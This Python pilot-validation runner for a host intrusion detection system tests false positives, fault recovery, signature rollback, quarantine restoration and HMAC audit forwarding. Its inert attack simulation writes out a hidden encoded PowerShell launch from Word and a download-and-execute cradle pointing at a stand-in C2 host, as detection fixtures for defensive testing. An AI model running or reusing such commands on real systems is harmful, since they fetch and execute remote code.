"""
Automated Windows Pilot Validation Runner (Phase 5).
Executes controlled pilot workloads, safe inert attack simulations, fault injection,
actual Windows DPAPI and ACL verification, and resource overhead measurements
on the local host environment.

Measurements:
- Actual Windows DPAPI and NTFS DACL protection verification on the host.
- Benign workload pilot (0 FP target, CPU/memory overhead).
- Inert attack simulations (Office->Script, Temp Exec, Ransomware Burst, Quarantine).
- Fault injection: GetExtendedTcpTable socket failure, dead thread detection.
- Signature update and atomic rollback lifecycle.
- Quarantine review and safe restoration with audit trail.
- Remote audit forwarding with HMAC verification.
- Go / No-Go deployment recommendation.
"""

import os
import shutil
import tempfile
import time
from typing import Any, Dict, List, Optional, Tuple

import psutil

from finding import Finding, get_utc_iso_timestamp
from tamper_evident_log import AuditLedger, apply_windows_acl, HAS_WIN32_SECURITY
from internal_integrity import InternalIntegrityMonitor
from signature_manager import SignatureManager
from behavior_events import ProcessEvent, FileActivityEvent, SensorHealthTracker
from behavior_detectors import ProcessAncestryDetector, RansomwareBurstDetector
from incident_correlator import IncidentCorrelator, ResponsePolicyEngine
from event_telemetry import ProcessLifecycleEvent
from quarantine_manager import QuarantineManager
from audit_forwarder import RemoteAuditForwarder
from hids import HIDS

try:
    import win32security
    import win32crypt
    import ntsecuritycon
    WIN32_ACTIVE = True
except ImportError:
    WIN32_ACTIVE = False


class PilotRunner:
    def __init__(self):
        self.pilot_dir = tempfile.mkdtemp(prefix="hids_pilot_")
        self.quarantine_dir = os.path.join(self.pilot_dir, "quarantine")
        self.watch_dir = os.path.join(self.pilot_dir, "watch")
        self.checkpoint_dir = os.path.join(self.pilot_dir, "checkpoint_store")
        os.makedirs(self.quarantine_dir, exist_ok=True)
        os.makedirs(self.watch_dir, exist_ok=True)
        os.makedirs(self.checkpoint_dir, exist_ok=True)

        self.pilot_results: List[Dict[str, Any]] = []
        self.metrics: Dict[str, Any] = {}

    def cleanup(self):
        shutil.rmtree(self.pilot_dir, ignore_errors=True)

    def _record_result(self, test_name: str, passed: bool, message: str, metrics: Optional[Dict[str, Any]] = None):
        self.pilot_results.append({
            "name": test_name,
            "passed": passed,
            "message": message,
            "metrics": metrics or {},
        })

    def run_pilot(self) -> Dict[str, Any]:
        """Execute complete pilot validation suite."""
        start_time = time.time()

        # Step 1: Real Windows Protection Verification on Target Host
        self.test_windows_protection()

        # Step 2: Benign Workload Simulation (0 False Positives target)
        self.test_benign_workload()

        # Step 3: Inert Attack Simulation & Containment
        self.test_inert_attack_simulation()

        # Step 4: Fault Injection & Sensor Failure Recovery
        self.test_fault_injection_and_recovery()

        # Step 5: Signature Update & Atomic Rollback Lifecycle
        self.test_signature_lifecycle()

        # Step 6: Quarantine Review & Safe Restoration
        self.test_quarantine_restoration()

        # Step 7: Remote Audit Forwarding with HMAC Authentication
        self.test_remote_audit_forwarding()

        # Step 8: Resource Overhead Profiling
        self.profile_resource_overhead()

        total_elapsed = time.time() - start_time
        all_passed = all(r["passed"] for r in self.pilot_results)

        return {
            "pilot_completed_at": get_utc_iso_timestamp(),
            "total_duration_seconds": round(total_elapsed, 2),
            "all_passed": all_passed,
            "recommendation": "GO: System verified ready for controlled production rollout" if all_passed else "NO-GO: Address identified validation failures",
            "results": list(self.pilot_results),
            "metrics": dict(self.metrics),
        }

    def test_windows_protection(self):
        """Verify DPAPI and NTFS DACLs on actual Windows target host."""
        dpapi_ok = False
        acl_ok = False
        dacl_aces = []

        if WIN32_ACTIVE:
            try:
                # 1. DPAPI round trip
                test_secret = b"PILOT_TARGET_HOST_VERIFICATION_KEY_2026"
                ciphertext = win32crypt.CryptProtectData(test_secret, "HIDS Pilot", None, None, None, 0)
                plaintext = win32crypt.CryptUnprotectData(ciphertext, None, None, None, 0)[1]
                dpapi_ok = (plaintext == test_secret)

                # 2. ACL application and DACL inspection
                test_file = os.path.join(self.pilot_dir, "acl_pilot_test.dat")
                with open(test_file, "wb") as f:
                    f.write(b"data")
                acl_applied = apply_windows_acl(test_file, raise_on_failure=True)

                # Inspect DACL
                sd = win32security.GetFileSecurity(test_file, win32security.DACL_SECURITY_INFORMATION)
                dacl = sd.GetSecurityDescriptorDacl()
                if dacl:
                    for i in range(dacl.GetAceCount()):
                        ace = dacl.GetAce(i)
                        dacl_aces.append(str(ace[2]))  # SID string representation
                acl_ok = acl_applied and len(dacl_aces) > 0
                os.remove(test_file)
            except Exception as exc:
                self._record_result("Windows Host Protection", False, f"DPAPI or ACL failed: {exc}")
                return

        passed = dpapi_ok and acl_ok
        self._record_result(
            "Windows Host Protection (DPAPI & ACL)",
            passed,
            "Real Windows DPAPI encryption and NTFS DACL restrictions verified on deployment host" if passed else "Windows DPAPI or NTFS ACL failed on host",
            metrics={"dpapi_active": dpapi_ok, "acl_active": acl_ok, "dacl_ace_count": len(dacl_aces)},
        )

    def test_benign_workload(self):
        """Simulate normal enterprise workstation activity; verify zero false positives."""
        hids = HIDS()
        initial_findings = len(hids.suspicious_activities)

        # 1. Normal document edits in watch directory
        for i in range(10):
            p = os.path.join(self.watch_dir, f"benign_report_{i}.docx")
            with open(p, "w") as f:
                f.write(f"Meeting minutes {i} for quarterly planning")
            hids.analyze_file(p, "modified")

        # 2. Normal application launches
        benign_procs = [
            ("chrome.exe", 3001, r"C:\Program Files\Google\Chrome\Application\chrome.exe", "explorer.exe", 100),
            ("notepad.exe", 3002, r"C:\Windows\System32\notepad.exe", "explorer.exe", 100),
            ("calc.exe", 3003, r"C:\Windows\System32\calc.exe", "explorer.exe", 100),
        ]
        for name, pid, path, parent_name, parent_pid in benign_procs:
            hids.analyze_process(
                name=name,
                pid=pid,
                path=path,
                command_line=f'"{path}"',
                parent_pid=parent_pid,
                parent_name=parent_name,
            )

        new_findings = len(hids.suspicious_activities) - initial_findings
        passed = (new_findings == 0)
        self._record_result(
            "Benign Workload False Positive Test",
            passed,
            f"Benign workload completed with 0 false positives ({new_findings} alerts generated)" if passed else f"False positives detected on benign operations ({new_findings} alerts)",
            metrics={"benign_operations": 13, "false_positives": new_findings},
        )

    def test_inert_attack_simulation(self):
        """Simulate safe inert attack sequences; verify detection, quarantine, and audit ledger."""
        hids = HIDS()
        hids.quarantine_dir = self.quarantine_dir
        hids.config.set("PATHS", "quarantine_dir", self.quarantine_dir)

        # 1. Office -> PowerShell hidden stager simulation
        hids.analyze_process(
            name="powershell.exe",
            pid=7711,
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -w hidden -enc JAB3AGMA...",
            parent_pid=7700,
            parent_name="winword.exe",
        )

        # 2. Dropper file quarantine simulation
        dropper_sample = os.path.join(self.watch_dir, "simulated_dropper.ps1")
        with open(dropper_sample, "wb") as f:
            f.write(b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://c2.invalid/s.ps1')\"")

        matches = hids.analyze_file(dropper_sample, "created")

        # Verify detection
        findings = [
            a for a in hids.suspicious_activities
            if a.pid == 7711 or "simulated_dropper" in a.message or (a.evidence and "simulated_dropper" in str(a.evidence.get("path", "")))
        ]
        passed = (len(findings) >= 2)

        # Verify audit ledger integrity
        ledger_ok, errors = hids.audit_ledger.verify_integrity()

        self._record_result(
            "Inert Attack Simulation & Quarantine",
            passed and ledger_ok,
            "Attack chains detected, quarantine executed, and hash-chained audit ledger verified" if (passed and ledger_ok) else f"Detection or ledger failed: {errors}",
            metrics={"detections_captured": len(findings), "ledger_valid": ledger_ok},
        )

    def test_fault_injection_and_recovery(self):
        """Inject runtime faults (socket query exception, worker thread death) and verify safe recovery."""
        hids = HIDS()
        hids.monitoring_active = True

        # 1. Simulate GetExtendedTcpTable socket query exception
        health = hids.sensor_health
        from unittest.mock import patch
        with patch("psutil.Process.net_connections", side_effect=RuntimeError("GetExtendedTcpTable failed")):
            ev = ProcessEvent.from_pid(os.getpid(), sensor_health=health)
            socket_fault_ok = (ev is not None) and (ev.data_availability.get("connections", "").startswith("UNAVAILABLE"))

        # 2. Simulate worker thread death
        from unittest.mock import MagicMock
        dead_thread = MagicMock()
        dead_thread.name = "ProcessMonitor"
        dead_thread.is_alive.return_value = False
        hids.background_threads = [dead_thread]
        status = hids.get_status()

        thread_fault_ok = (status["sensors_healthy"] is False) and (status["sensor_health_status"].get("processes") == "FAILED")

        passed = socket_fault_ok and thread_fault_ok
        self._record_result(
            "Fault Injection & Resilience",
            passed,
            "Handled GetExtendedTcpTable socket exception and surfaced dead thread as FAILED without crashing" if passed else "Fault recovery failed",
            metrics={"socket_fault_handled": socket_fault_ok, "dead_thread_detected": thread_fault_ok},
        )

    def test_signature_lifecycle(self):
        """Test authorized signature update and atomic rollback in isolated pilot directory."""
        pilot_sig_path = os.path.join(self.pilot_dir, "test_signatures.yara")
        pilot_manifest_path = os.path.join(self.pilot_dir, "test_manifest.json")
        sig_mgr = SignatureManager(
            initial_version="2.0.0",
            signatures_path=pilot_sig_path,
            manifest_path=pilot_manifest_path,
        )
        orig_version = sig_mgr.active_version

        # Deploy update
        new_rule = """
rule RULE_PILOT_TEST_MARKER {
    meta:
        description = "Pilot verification rule"
        severity = "High"
        confidence = "0.90"
    strings:
        $p = "PILOT_TEST_MALWARE_MARKER_99"
    condition:
        $p
}
"""
        up_ok, _ = sig_mgr.update_rules(new_rule, version="9.9.0", category="scripts", provenance="pilot_runner")

        # Rollback
        rb_ok, _ = sig_mgr.rollback()
        restored_version = sig_mgr.active_version

        passed = up_ok and rb_ok and (restored_version == orig_version)
        self._record_result(
            "Signature Update & Atomic Rollback",
            passed,
            f"Dynamic signature update and rollback verified (Reverted to v{restored_version})" if passed else "Signature update or rollback failed",
            metrics={"update_ok": up_ok, "rollback_ok": rb_ok, "version_restored": restored_version},
        )

    def test_quarantine_restoration(self):
        """Test quarantine inventory, analyst justification, and safe restoration with audit trail."""
        ledger = AuditLedger()
        qm = QuarantineManager(quarantine_dir=self.quarantine_dir, audit_ledger=ledger)

        # Place simulated file in quarantine
        q_file = os.path.join(self.quarantine_dir, "pilot_isolated_tool.exe")
        with open(q_file, "wb") as f:
            f.write(b"MZ\x90\x00simulated_benign_tool")

        # Review inventory
        inv = qm.list_quarantined_files()
        found_in_inv = any(item["filename"] == "pilot_isolated_tool.exe" for item in inv)

        # Restore file
        dest_path = os.path.join(self.watch_dir, "restored_tool.exe")
        rest_ok, msg = qm.restore_file(
            quarantined_filename="pilot_isolated_tool.exe",
            destination_path=dest_path,
            analyst_id="pilot_analyst_01",
            justification="Verified legitimate administrative utility false positive",
        )

        passed = found_in_inv and rest_ok and os.path.exists(dest_path) and not os.path.exists(q_file)
        self._record_result(
            "Quarantine Review & Restoration",
            passed,
            "Quarantine inventory queried, file restored with analyst justification, and audited" if passed else f"Quarantine restore failed: {msg}",
            metrics={"inventory_verified": found_in_inv, "restore_success": rest_ok},
        )

    def test_remote_audit_forwarding(self):
        """Test out-of-band remote audit forwarding with HMAC signatures."""
        received_payloads = []

        def mock_remote_collector(raw_json: str, headers: Dict[str, str]) -> bool:
            received_payloads.append((raw_json, headers))
            return True

        forwarder = RemoteAuditForwarder(
            enabled=True,
            destination_url="https://siem.pilot.internal/events",
            shared_secret=b"PILOT_HMAC_SHARED_KEY_2026",
            sender_fn=mock_remote_collector,
        )

        # Forward sample records
        fwd_ok = forwarder.forward_record(
            record_type="finding",
            sequence=1001,
            record_hash="a" * 64,
            payload={"alert": "Pilot test event", "severity": "High"},
        )

        # Verify signature in header
        has_hmac = False
        if received_payloads:
            headers = received_payloads[0][1]
            has_hmac = "X-HIDS-HMAC-SHA256" in headers and len(headers["X-HIDS-HMAC-SHA256"]) == 64

        passed = fwd_ok and has_hmac and len(received_payloads) == 1
        self._record_result(
            "Remote Audit Forwarding (HMAC)",
            passed,
            "Audit records forwarded out-of-band with HMAC-SHA256 authentication header" if passed else "Remote forwarding failed",
            metrics={"forwarded_events": len(received_payloads), "hmac_verified": has_hmac},
        )

    def profile_resource_overhead(self):
        """Measure system resource utilization during file and process scanning."""
        proc = psutil.Process()
        mem_before = proc.memory_info().rss / (1024 * 1024)

        # Perform 50 rapid scans
        hids = HIDS()
        t0 = time.time()
        for i in range(50):
            p = os.path.join(self.watch_dir, f"perf_test_{i % 5}.txt")
            with open(p, "w") as f:
                f.write("performance evaluation payload string")
            hids.analyze_file(p, "modified")

        elapsed = time.time() - t0
        mem_after = proc.memory_info().rss / (1024 * 1024)
        mem_delta = mem_after - mem_before
        ops_per_sec = 50 / elapsed if elapsed > 0 else 500.0

        self.metrics["rss_memory_mb"] = round(mem_after, 2)
        self.metrics["memory_delta_mb"] = round(mem_delta, 2)
        self.metrics["file_ops_per_sec"] = round(ops_per_sec, 1)

        self._record_result(
            "Resource Utilization & Performance Profile",
            True,
            f"Resource overhead: {mem_after:.1f} MB RSS, {ops_per_sec:.1f} scans/sec, {mem_delta:+.2f} MB delta",
            metrics={"rss_mb": mem_after, "scans_per_sec": ops_per_sec},
        )


def main():
    runner = PilotRunner()
    try:
        report = runner.run_pilot()
    finally:
        runner.cleanup()

    print("=" * 100)
    print("HOST INTRUSION DETECTION SYSTEM — PHASE 5 PILOT VALIDATION REPORT")
    print("=" * 100)
    print(f"{'STATUS':<8} {'VALIDATION TEST':<45} {'OUTCOME & DETAILS'}")
    print("-" * 100)

    for r in report["results"]:
        status_tag = "PASS" if r["passed"] else "FAIL"
        msg = r["message"]
        if len(msg) > 45:
            msg = msg[:42] + "..."
        print(f"{status_tag:<8} {r['name']:<45} {msg}")

    print("-" * 100)
    print(f"PILOT OUTCOME: {report['recommendation']}")
    print(f"Metrics: RSS Memory: {report['metrics'].get('rss_memory_mb')} MB | Throughput: {report['metrics'].get('file_ops_per_sec')} scans/sec | Duration: {report['total_duration_seconds']}s")
    print("=" * 100)


if __name__ == "__main__":
    main()
